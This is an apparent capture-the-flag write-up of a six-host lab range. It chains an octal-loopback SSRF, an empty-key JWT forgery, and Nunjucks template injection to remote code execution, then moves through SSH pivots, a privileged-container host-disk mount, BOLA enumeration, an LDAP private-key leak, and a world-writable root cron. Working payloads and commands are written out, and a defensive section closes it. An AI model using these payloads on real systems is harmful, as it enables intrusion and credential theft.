# Beneath the Surface — six credentials in six different stores, from an octal SSRF to a world-writable root cron

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Beneath the Surface |
| **Category** | Network Exploitation (NX) — multi-tier pivot chain |
| **Difficulty** | Multi-tier mission · 6 of 6 flags (1,310 pts) |
| **Target** | SSH `<access-ip>:2222` → toolbox `10.10.10.5`; estate `10.10.10.0/24 → 10.10.20.0/24 → 10.10.30.0/24` |
| **Flags** | 6 flags — `FLAG{db1833f6136003fabae684e1fa6bca41}`, `FLAG{5b8b146a3e33af6eba3735c1f285607c}`, `FLAG{fa9ed5e57c60e86a5116675735aea928}`, `FLAG{6fb54fd4aefc8b2999353a40ecffbe41}`, `FLAG{7a67b7a52616aab435d9003b99056de9}`, `FLAG{e92226d0ba1dcafa8aeb76099887365f8032a3f517cd987aaf34c0c8015e3602}` |

**Print edition:** [`pdf/beneath-the-surface.pdf`](../pdf/beneath-the-surface.pdf)

## TL;DR

Drayburn Analytics is a six-host estate across three segments, reached from one SSH foothold on an
"integration workstation". Every hop is firewalled to the host immediately before it, and **each host
hands over the next host's credential** — but never from the same kind of store. The DMZ portal's URL
fetcher validates the host by string match, so the octal form `0177.0.0.1` reaches the loopback-only
status service and its hard-coded `INTERNAL_API_KEY`; the JWT verifier resolves `kid` as a **file path**,
so `kid=/dev/null` signs with an empty HMAC key, and an unsandboxed Nunjucks renderer turns that into RCE
as `nodeapp`. The webfront's `id_rsa` is authorised for `deployer` on the app host, who is in the
**`docker`** group on a *privileged* container — which on this range means the outer host's
`/var/lib/docker/overlay2`, including the message-queue image. The data API serves any record by
base64-encoded integer, and record **999** — one past the dataset range — is the LDAP sync
configuration. The msgqueue image carries both a marker and the rotation publisher that republishes the
LDAP admin password; that binds, and `vault_admin` carries a private key in a non-standard
`x-sshBackupKey` attribute. The vault runs a **`0777` script from root's crontab every minute**, which
prints the protected value. Six flags, six stores, 1,310 points.

## The brief

> Drayburn Analytics Group, a data-integration firm and a vendor front in the Relay. Its platform runs on
> a small self-hosted Linux estate split across three network segments — a DMZ analytics portal and
> integration workstation, an internal data API with a document store and message broker, and a secure
> identity directory and vault server. You start from a foothold you already hold on the integration
> workstation; only the analytics portal is reachable from there, and every deeper segment is firewalled
> behind a trust boundary you must earn your way across. Work inward, harvest the credentials each host
> yields, cross the segments in the correct order, and recover the protected value held on the vault
> server.

**Flag format:** one `FLAG{...}` per slot — *except the vault objective, which is stored unwrapped* ·
**Skills:** Network Exploitation, Web Exploitation, Database Exploitation · **Foothold:**
`pentest / DrayburnOps2026!` on the integration workstation

## What we were looking at

| Host | Address | Services seen | Reachable from |
|---|---|---|---|
| toolbox (foothold) | `10.10.10.5` | SSH (`/entrypoint.sh`, `/etc/range/firewall.sh` readable) | us |
| webfront | `10.10.10.20` | `:3000` `dag-portal` (Express 4 / Node 14, `/opt/dag-portal`), `:2222` sshd | toolbox |
| appserver | `10.10.20.10` | `:22` sshd (key), `:5000` data API (Flask) | webfront |
| msgqueue | `10.10.20.30` | `:1883` MQTT, `:22` | appserver |
| directory | `10.10.30.10` | `:389` OpenLDAP | appserver |
| vault | `10.10.30.20` | `:22` SSH | appserver (address-trusted) |

`/etc/hosts` on the toolbox is the whole map, and `/etc/range/firewall.sh` states the model: every host's
**INPUT is default-drop with a source-IP allow-list**, every host's **OUTPUT is open**. An empty scan
therefore means "wrong source", not "dead host". The foothold is deliberately disposable: no sudo,
`CapEff=0`, stock SUID set, IPv6 disabled per interface with only `::1` on loopback. One structural
detail mattered later — the app host is a **privileged container** on the range host, and its own
`dockerd` is *nested*: it owns a single container (`mongo_data`) and cannot see its siblings.

## Attack chain at a glance

```text
 [1] webfront 10.10.10.20:3000   dag-portal (Express 4 / Node 14)
      │  ?url=http://0177.0.0.1:7070/api/internal/status   ← octal beats a string blocklist
      │  → INTERNAL_API_KEY 987ffbd08936047ace593e7ad931801d
      │  JWT kid=/dev/null → empty HMAC key → admin ; Nunjucks SSTI (autoescape:false)
      ├─▶ Data Drain_1  FLAG{db1833f6136003fabae684e1fa6bca41}
      │  /home/nodeapp/.ssh/id_rsa  ← the pivot key
      ▼
 [2] appserver 10.10.20.10:22    ssh -i id_rsa deployer@10.10.20.10
      │  groups = deployer, 102(docker)  →  privileged container on the range host
      ├─▶ Data Drain_2  FLAG{5b8b146a3e33af6eba3735c1f285607c}
      ▼
 [3] data API 10.10.20.10:5000   GET /api/datasets/OTk5   ← BOLA, id 999 = internal_config
      │  ldap_sync_dn + directory address
      ├─▶ Data Drain_3  FLAG{fa9ed5e57c60e86a5116675735aea928}
      ▼
 [4] msgqueue image             mknod host LVM block dev → mount → /var/lib/docker/overlay2
      │  .../diff/opt/dag-scripts/.mqtt_marker  +  ldap_rotation_publisher.sh
      ├─▶ Data Drain_4  FLAG{6fb54fd4aefc8b2999353a40ecffbe41}
      ▼
 [5] directory 10.10.30.10:389   cn=admin bind (password republished by the publisher)
      │  uid=vault_admin → description + x-sshBackupKey (full private key)
      ├─▶ Data Drain_5  FLAG{7a67b7a52616aab435d9003b99056de9}
      ▼
 [6] vault 10.10.30.20:22        /etc/cron.d/vault-health → /opt/scripts/health_check.sh (0777, root)
      └─▶ Data Drain_6  FLAG{e92226d0ba1dcafa8aeb76099887365f8032a3f517cd987aaf34c0c8015e3602}
```

## Mission map

| Tier | Host | Trust boundary | What it gave us |
|---|---|---|---|
| 0 | toolbox `10.10.10.5` | foothold | `/etc/hosts`, firewall model, no privileges, IPv6 off |
| 1 | webfront `10.10.10.20` | toolbox → DMZ | SSRF → API key → empty-key JWT → SSTI → `nodeapp`; **Data Drain_1** + `id_rsa` |
| 2 | appserver `10.10.20.10` | DMZ → internal | `deployer` SSH, `docker` group, co-located Mongo root secret; **Data Drain_2** |
| 3 | data API `:5000` | same host, other service | BOLA past the dataset range → LDAP sync config; **Data Drain_3** |
| 4 | msgqueue `10.10.20.30` | internal → image layer | marker + LDAP rotation publisher from the host overlay; **Data Drain_4** |
| 5 | directory `10.10.30.10` | internal → identity | admin bind, `x-sshBackupKey` = `vault_admin` key; **Data Drain_5** |
| 6 | vault `10.10.30.20` | identity → secure | writable root cron → `/root/protected_value`; **Data Drain_6** |

## Flag ledger

| Flag | Slot | Host / path |
|---|---|---|
| `FLAG{db1833f6136003fabae684e1fa6bca41}` | Data Drain_1 (340) | webfront — `/home/nodeapp/tier_marker.txt` |
| `FLAG{5b8b146a3e33af6eba3735c1f285607c}` | Data Drain_2 (210) | appserver — `~deployer/tier_marker.txt` |
| `FLAG{fa9ed5e57c60e86a5116675735aea928}` | Data Drain_3 (210) | data API — dataset record `999` (`ldap_sync_config`) |
| `FLAG{6fb54fd4aefc8b2999353a40ecffbe41}` | Data Drain_4 (210) | msgqueue image — `/opt/dag-scripts/.mqtt_marker` |
| `FLAG{7a67b7a52616aab435d9003b99056de9}` | Data Drain_5 (210) | directory — `uid=vault_admin` `description` |
| `FLAG{e92226d0ba1dcafa8aeb76099887365f8032a3f517cd987aaf34c0c8015e3602}` | Data Drain_6 (130) | vault — root-only `/root/protected_value`, wrapped at submission |

## Reconnaissance

1. Land on the foothold and read the range model before scanning anything.

```bash
$ ssh -p 2222 pentest@<access-ip>          # toolbox 10.10.10.5
$ cat /etc/hosts /entrypoint.sh /etc/range/firewall.sh
10.10.10.5   toolbox
10.10.10.20  webfront
10.10.20.10  appserver
10.10.20.30  msgqueue
10.10.30.10  directory
10.10.30.20  vault
```

**Read:** only `webfront` is in the toolbox's allow-list; the deeper hosts answer nothing from here by
design.

2. Sweep the DMZ and fingerprint the portal.

```bash
$ nmap -Pn -sT -p- --min-rate 2000 10.10.10.0/24
# 10.10.10.20: 3000 (dag-portal), 2222 (sshd)   ·   10.10.10.5: 22/2222 (toolbox)
$ curl -s http://10.10.10.20:3000/
# "Drayburn Analytics Portal" — links: /admin and /api/datasets/preview
```

3. Trip `/admin` deliberately, and measure the delay instead of guessing at it.

```bash
$ curl -s -i http://10.10.10.20:3000/admin | head -5
HTTP/1.1 429 Too Many Requests
X-RateLimit-Limit: 1
X-RateLimit-Remaining: 0
{"error":"Too Many Requests","retryAfter":30}
```

**Read:** the first request of a fresh instance already returns `429` with `Remaining: 0` — nothing we
sent consumed the slot. `express-rate-limit` v8 masks an IPv4-mapped peer (`::ffff:10.10.10.x`) to
`::/56`, so every IPv4 client and the portal's own health beacon share one bucket. `Retry-After` climbed
2, 4, 6, 8 s from our hits *and gained two hits per 43 s of silence*: the beacon is the consumer. A gzip
crash (CVE-2026-111181) resets the store, but the first post-restart request is still `429` — the
in-process healthcheck beats any network client in under 30 ms. The bypass this predicts is a native IPv6
source, which the foothold cannot supply. **`/admin` is a decoy; the fetcher beside it is not.**

4. From the webfront RCE, enumerate the deeper segments.

```bash
for t in 10.10.20.30:22 10.10.20.30:1883 10.10.30.10:389 10.10.30.20:22; do ... done
# msgqueue 22 + 1883 open, directory 389 open, vault 22 open — nothing else in 1-10000
```

## The investigation

### Tier 1 — the blocklist compares a string, and the JWT key is a filename

`/api/datasets/preview?url=` fetches server-side. `isBlockedUrl()` matches `^https?://([^/:?#\s]+)`
against `localhost|127.0.0.1|::1|0.0.0.0` — a *literal* string test. The octal form `0177.0.0.1` is
loopback to `inet_aton` and not to the regex, so it reached the loopback-only status service on `:7070`,
which returned its configuration including `INTERNAL_API_KEY`. The value was the **hard-coded default**
in `server.js`; the deployment never overrode it. The source also carried two comments that confirmed
both halves of the tier — that the blocklist "can be bypassed with the octal form", and that the renderer
is "no sandbox, no autoescape — intentional vuln".

`resolveJwtSecret(kid)` is `fs.readFileSync(kid)` with a `Buffer.alloc(0)` fallback, so `kid=/dev/null`
signs with an **empty** HMAC key: `HMAC-SHA256("", header.payload)`. That forged token reached
`/api/admin/templates/render`, where one Nunjucks expression became RCE as `nodeapp`.
`/home/nodeapp/tier_marker.txt` is flag 1; `/home/nodeapp/.ssh/id_rsa` is the pivot key.

One operational wrinkle: a bare `execSync` freezes Node's event loop and the request dies with
`spawnSync /bin/sh ETIMEDOUT`, so every command in that session carried `{timeout: 35000}`.

### Tier 2 — only the username was missing

The webfront key was in hand and the app host accepts it *for the segment*, so the task reduced to naming
the account. `appsvc` — the obvious name from the range's own `start-service.sh` pattern — exists with no
password and no authorised key: timing it against a non-existent user (~3.1 s vs ~3.7–4.3 s) said so
early, and 250+ password attempts against it were wasted effort. The account that works is the
**deployment** identity: `deploy` fails, **`deployer`** succeeds.

```bash
ssh -i /home/nodeapp/.ssh/id_rsa deployer@10.10.20.10 'id; hostname'
# uid=1000(deployer) gid=1000(deployer) groups=1000(deployer),102(docker)
```

`~deployer/tier_marker.txt` is flag 2. The `docker` membership is the real prize: `docker inspect
mongo_data` hands over the co-located service's root secret, and — because this host is itself a
privileged container — the daemon is also the door to the outer host.

### Tier 3 — the record one id past the range

`/api/datasets/<base64(int)>` performs no ownership check and does not cap the integer. Ids 1–998 are
`type: dataset`; **999** is the first `type: internal_config` document, `ldap_sync_config`, carrying the
directory address, the sync DN and a `tier_marker`. Id 1000 is a migration decoy whose `temp_pass` is
deliberately unusable. The list endpoint filters `type != internal_config`, which is itself the tell that
a config document exists — and any non-numeric base64 returns `400 Invalid dataset ID encoding`, so the
parser is integer-only.

### Tier 4 — nothing on the bus, so we took the image

Both `1883` and `22` are reachable from the app host. The broker accepts any credentials and grants `#`,
but retains nothing: an hour of watching plus a nudge burst on `internal/auth/trigger_rotation` produced
only our own publishes. The marker is **inside the msgqueue image**, and the `docker` group is the way to
the image layer — but the app host's daemon is *nested* and sees only `mongo_data`. The outer containers
belong to the range host, and the app host is privileged, so the path is: find the host's block device in
`/proc/1/mountinfo`, `mknod` it inside a throwaway container, mount it, and read
`/var/lib/docker/overlay2/*/diff/`. That exposes **every** container's filesystem, including
`/opt/dag-scripts/.mqtt_marker` (flag 4) and `ldap_rotation_publisher.sh`, which documents the topics and
the LDAP admin password it republishes every 300 s — the credential the next tier actually needs.

### Tier 5 — a stale password proved rotation was real

Record 999's `cn=sync` password returns `Invalid credentials (49)` even though the DN and base are right,
and anonymous binds return `No such object` because OpenLDAP hides the DIT without a bind. A *correct DN
with a wrong password* is the shape of rotation, not of a wrong DN. The publisher's `LDAP_ADMIN_PASS`
bound immediately, and `uid=vault_admin,ou=vault_access` carried two unusual attributes: a `description`
holding flag 5, and `x-sshBackupKey` on an object class (`x-sshKeyHolder`) that exists nowhere in stock
OpenLDAP. The value base64-decodes to a complete OpenSSH private key for `vault_admin`.

### Tier 6 — the cron script was already writable

```bash
ssh -i /tmp/vk vault_admin@10.10.30.20 'cat /etc/cron.d/vault-health; ls -la /opt/scripts'
# * * * * * root /opt/scripts/health_check.sh
# -rwxrwxrwx 1 root root 230 health_check.sh
```

No ownership change was needed: the script is `0777`, so `vault_admin` overwrites the payload directly and
root runs it within a minute. The objective is the one place the mission breaks its own pattern —
`/root/protected_value` holds a bare 64-hex string, not a `FLAG{...}` wrapper, so it is wrapped at
submission per the mission's stated format.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| 90 requests to `/admin` over 18 min, 16 min of silence, then timed single shots | `429` throughout | A tolerable slow-down; the bucket never frees for network clients |
| 192 header names (`X-Beacon-Id`, `X-Api-Key`, `Authorization`, … fresh UUIDs), every method, sub-paths, absolute-URI, encoded variants, WebSocket upgrade | `429` | A per-request or client-controllable limiter key |
| `X-Forwarded-For` / `X-Real-IP` / `CF-Connecting-IP` / `True-Client-IP` spoofs | Delay kept climbing 8→26 s | `trust proxy` is off; the key is not header-derived |
| Crash-to-reset (gzip body, CVE-2026-111181) then immediate request | Store reset, still `429` | Any chance of beating the in-process beacon |
| Enabling IPv6 on the toolbox to get a different `/56` bucket | `CapEff=0`, `disable_ipv6=1` per interface | The documented bypass; the foothold cannot supply it |
| 250+ passwords against `appsvc` (and `deploy`) | `Permission denied` | Reuse of any secret we had; the username was the unknown, not the password |
| Timing the sshd to identify the account | Noisy: one round flipped sign | Timing alone proves "no password", never the name |
| Aggressive polling of the BOLA endpoint | Workers wedged, API silent until restart | Brute-force enumeration; one warm-up then a gentle walk |
| MQTT `#` subscription plus nudge bursts, both segments | Only our own echoes | A retained message or a bus-delivered marker |
| `docker inspect` / `docker ps` on the app host, looking for msgqueue | Only `mongo_data` visible | That the nested daemon owns its siblings — it does not |

Two things in that table are worth keeping: the 429 was **a measurement, not a setback** (the shared-key
collapse took twenty minutes to prove and one line to explain), and the sshd timing oracle had the wrong
shape for the job — an authorised-key oracle over service/deploy/app names beats a password dictionary.

## The breakthrough

Two observations, in sequence, and one structural fact.

The portal's fetcher validates a **string**, so an octal literal walks past it; and the JWT verifier's
`kid` is a **path**, so `/dev/null` is an empty key. Those two give the DMZ.

The structural fact unlocks the rest: the app host runs a **nested `dockerd` inside a privileged
container**. `docker ps` shows one container, so the obvious conclusion is "nothing here" — but a
privileged container can `mknod` and `mount` the *outer* host's block device, and
`/var/lib/docker/overlay2` then exposes every sibling image. That is "the group membership that reads
other services' secrets" taken to its end — the marker, and the rotation publisher carrying the LDAP admin
password.

## Exploitation

### Tier 1 — SSRF → API key → empty-key JWT → SSTI (Data Drain_1)

```bash
# the blocklist matches the literal host, so the octal form reaches loopback :7070
curl -s 'http://10.10.10.20:3000/api/datasets/preview?url=http://0177.0.0.1:7070/api/internal/status'
# {"INTERNAL_API_KEY":"987ffbd08936047ace593e7ad931801d","APP_SERVER_ADDR":"http://10.10.20.10:5000",...}
```

```python
# kid is a file path; /dev/null is empty, so the HMAC key is the empty string
import jwt
tok = jwt.encode({"role": "admin", "sub": "ops", "iat": 1700000000},
                 b"", algorithm="HS256",
                 headers={"kid": "/dev/null", "alg": "HS256"})
```

```bash
# autoescape:false and no sandbox — one expression, executed
curl -s -X POST http://10.10.10.20:3000/api/admin/templates/render \
  -H "Authorization: Bearer <token>" -H 'Content-Type: application/json' \
  -d '{"template":"{{range.constructor(\"return global.process.mainModule.require(\\\"child_process\\\").execSync(\\\"cat /home/nodeapp/tier_marker.txt\\\",{timeout:35000}).toString()\")()}}"}'
FLAG{db1833f6136003fabae684e1fa6bca41}
```

`/home/nodeapp/.ssh/id_rsa` is harvested in the same session.

### Tier 2 — deployer SSH and the docker group (Data Drain_2)

```bash
ssh -i /home/nodeapp/.ssh/id_rsa deployer@10.10.20.10 'id'
# uid=1000(deployer) gid=1000(deployer) groups=1000(deployer),102(docker)
cat ~deployer/tier_marker.txt
FLAG{5b8b146a3e33af6eba3735c1f285607c}

docker inspect mongo_data --format '{{range .Config.Env}}{{println .}}{{end}}'
# MONGO_INITDB_ROOT_USERNAME=dagadmin
# MONGO_INITDB_ROOT_PASSWORD=<redacted>
```

### Tier 3 — BOLA past the dataset range (Data Drain_3)

```bash
# "999" -> base64 = OTk5 ; the handler checks the key, never the object's owner
curl -s -H "X-API-Key: 987ffbd08936047ace593e7ad931801d" \
     http://10.10.20.10:5000/api/datasets/OTk5
# {"id":999,"type":"internal_config","name":"ldap_sync_config",
#  "ldap_sync_dn":"cn=sync,dc=drayburn,dc=local","ldap_host":"10.10.30.10",
#  "ldap_base":"dc=drayburn,dc=local","tier_marker":"FLAG{fa9ed5e57c60e86a5116675735aea928}"}
```

### Tier 4 — the image layer through the privileged host (Data Drain_4)

```bash
# the nested dockerd owns only mongo_data; the outer host disk holds the siblings
docker run --rm --privileged -v /dev:/dev --entrypoint bash mongo:6.0 -c '
  mknod /tmp/dm b 253 0; mkdir -p /h; mount /tmp/dm /h
  cat /h/var/lib/docker/overlay2/*/diff/opt/dag-scripts/.mqtt_marker'
FLAG{6fb54fd4aefc8b2999353a40ecffbe41}
```

The same overlay holds `ldap_rotation_publisher.sh`:

```bash
TOPIC_ROTATE="internal/auth/ldap_rotation"
TOPIC_TRIGGER="internal/auth/trigger_rotation"
LDAP_ADMIN_PASS="${LDAP_ADMIN_PASS:-<redacted>}"     # republished every 300 s and on trigger
```

### Tier 5 — admin bind and the non-standard attribute (Data Drain_5)

```bash
ldapsearch -o ldif-wrap=no -x -LLL -H ldap://10.10.30.10:389 \
  -D "cn=admin,dc=drayburn,dc=local" -w '<publisher password>' \
  -b "ou=vault_access,dc=drayburn,dc=local" "(uid=vault_admin)" x-sshBackupKey description
# objectClass: x-sshKeyHolder
# x-sshBackupKey:: LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K...
# description: FLAG{7a67b7a52616aab435d9003b99056de9}
```

The attribute decodes to a complete OpenSSH private key for `vault_admin`.

### Tier 6 — writable root cron (Data Drain_6)

```bash
ssh -i /tmp/vk vault_admin@10.10.30.20 'ls -la /opt/scripts/health_check.sh'
# -rwxrwxrwx 1 root root 230 /opt/scripts/health_check.sh

cat > /opt/scripts/health_check.sh <<'EOS'
#!/usr/bin/env bash
{ ls -la /root; for f in /root/*; do [ -f "$f" ] && { echo "### $f"; cat "$f"; }; done; } \
  > /tmp/vaultroot.txt 2>&1
chmod 666 /tmp/vaultroot.txt
EOS
sleep 75; cat /tmp/vaultroot.txt
# ### /root/protected_value
# e92226d0ba1dcafa8aeb76099887365f8032a3f517cd987aaf34c0c8015e3602
```

## Capturing the flag

```text
Data Drain_1  FLAG{db1833f6136003fabae684e1fa6bca41}
Data Drain_2  FLAG{5b8b146a3e33af6eba3735c1f285607c}
Data Drain_3  FLAG{fa9ed5e57c60e86a5116675735aea928}
Data Drain_4  FLAG{6fb54fd4aefc8b2999353a40ecffbe41}
Data Drain_5  FLAG{7a67b7a52616aab435d9003b99056de9}
Data Drain_6  FLAG{e92226d0ba1dcafa8aeb76099887365f8032a3f517cd987aaf34c0c8015e3602}
```

Five arrived as complete `FLAG{...}` strings in files, records and attributes. The sixth is the mission's
deliberate exception: `/root/protected_value` contains the bare 64-hex value (the image's `flag.b64` is
base64 of the same hex), so it is wrapped at submission. All six were accepted by the platform.

## How we solved it — reasoning

- **Evidence first: a `429` on the first request is a diagnosis.** A fresh instance with `Remaining: 0`
  can only mean the key is shared, and measuring `Retry-After` against deliberate silence proved the
  ~20 s beacon and the IPv4-mapped `/56` collapse. That measurement deleted a day of header-spoofing
  ideas before we spent them.
- **Read the code the first RCE gives you.** `server.js` named both Tier-1 flaws in comments — the octal
  bypass and "no sandbox, no autoescape" — and `resolveJwtSecret()` showed the key is a filename.
- **A correct DN with a wrong password means rotation.** The sync credential failing with `49` while the
  DN and base were right pointed at a republished secret, not a bad path.
- **"Reads other services' secrets" is a group, and a privileged container is a host.** The nested
  `dockerd` showing one container is not a dead end; it is the signal to go around it, to the outer
  host's overlay.
- **Look one id past the range.** Dataset browsers always have a config document adjacent to the data,
  and the list endpoint's `type != internal_config` filter is the confession.
- **Check the mode, not the owner.** The cron script needed no escalation because it was already `0777`
  and already executed by root.
- **The generalisable lesson:** on a segmented range, each hop gives you a *credential store*, and the
  store changes every time — a file, a record, a message, an LDAP attribute, a writable script. Look for
  what the host can *read*, not just for what it will let you *break*.

## Traps and gotchas

- **Do not hammer the BOLA endpoint.** Mongo is lazily connected with a small worker pool; early
  aggressive polling wedges every worker and the API answers nothing until the host restarts.
- **`#` does not match `$`-prefixed MQTT topics**, and the broker resets a client that publishes a large
  burst on one connection — reconnect between batches.
- **Timing oracles on sshd are noisy.** A single round flipped sign; only a repeated alternating loop is
  meaningful, and even then it proves "no password", never the username.
- **The nested dockerd hides sibling containers.** `docker inspect` alone cannot reach the msgqueue
  marker; the privileged container plus host-LVM mount is what does.
- **`/admin`'s 30-second delay is a decoy** (a rate limiter), not a timing side channel.
- **The vault objective is not pre-formatted** — wrap the bare hex in `FLAG{}` before submitting.
- **Octal beats string blocklists** (`0177.0.0.1`, `2130706433`, `127.1`) — test the canonical-host
  parser, not the regex.
- **`kid` is a path.** Always try `kid=/dev/null` and `kid=../../../../dev/null` against a JWT verifier.

## Defending against this

- **Resolve, then allow-list.** Parse the URL, resolve the hostname, and check the *resolved address*;
  bind health and metrics endpoints to a UNIX socket or an authenticated proxy.
- **Never resolve JWT keys from a client-supplied path.** Pin `kid` to a key set in memory or a KMS and
  reject `/dev/*` and any separator.
- **Treat `docker` group membership as root.** On a privileged container it *is* the host: remove it from
  service accounts and never run nested daemons with `--privileged` or device access.
- **Authorise objects, not just callers.** BOLA protection is a per-object check plus a hard cap on
  enumerable integer ids.
- **Rotate through a secret manager, not a message bus**, and never ship a private key as an LDAP
  attribute — custom object classes are not a vault.
- **No `0777` files that root executes.** Cron targets should be root-owned, `0755`, in a directory the
  job's account cannot write.

## Appendix — secrets recovered during this mission

| Secret | Value | Where |
|---|---|---|
| `INTERNAL_API_KEY` (hard-coded default) | `987ffbd08936047ace593e7ad931801d` | webfront `server.js`, via SSRF to `127.0.0.1:7070` |
| Mongo root (co-located service) | `dagadmin` / redacted | app host, `docker inspect mongo_data` |
| LDAP sync (rotated, stale) | `cn=sync,dc=drayburn,dc=local` / redacted | data API, dataset `999` |
| LDAP admin (republished) | `cn=admin,dc=drayburn,dc=local` / redacted | msgqueue overlay, `ldap_rotation_publisher.sh` |
| `vault_admin` SSH key | `x-sshBackupKey` (base64 OpenSSH key) | directory, `ou=vault_access` |
| Migration decoy (unusable) | `MIGRATION_TEMP_DO_NOT_USE_7g4kPx` | data API, dataset `1000` |

## Tags

`ssrf`, `octal-loopback`, `jwt-kid`, `empty-hmac`, `nunjucks-ssti`, `docker-group`,
`container-escape`, `bola`, `idor`, `mqtt`, `credential-rotation`, `openldap`, `custom-attribute`,
`cron-privesc`, `world-writable`, `multi-tier-pivot`, `fifthdomain`, `adfcsa`, `csc-2026`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(access IP `<access-ip>:2222` → toolbox `10.10.10.5`); instance IPs rotate per deployment and the estate
hostnames above come from `/etc/hosts` on the foothold. All six flags were accepted by the platform. The
challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
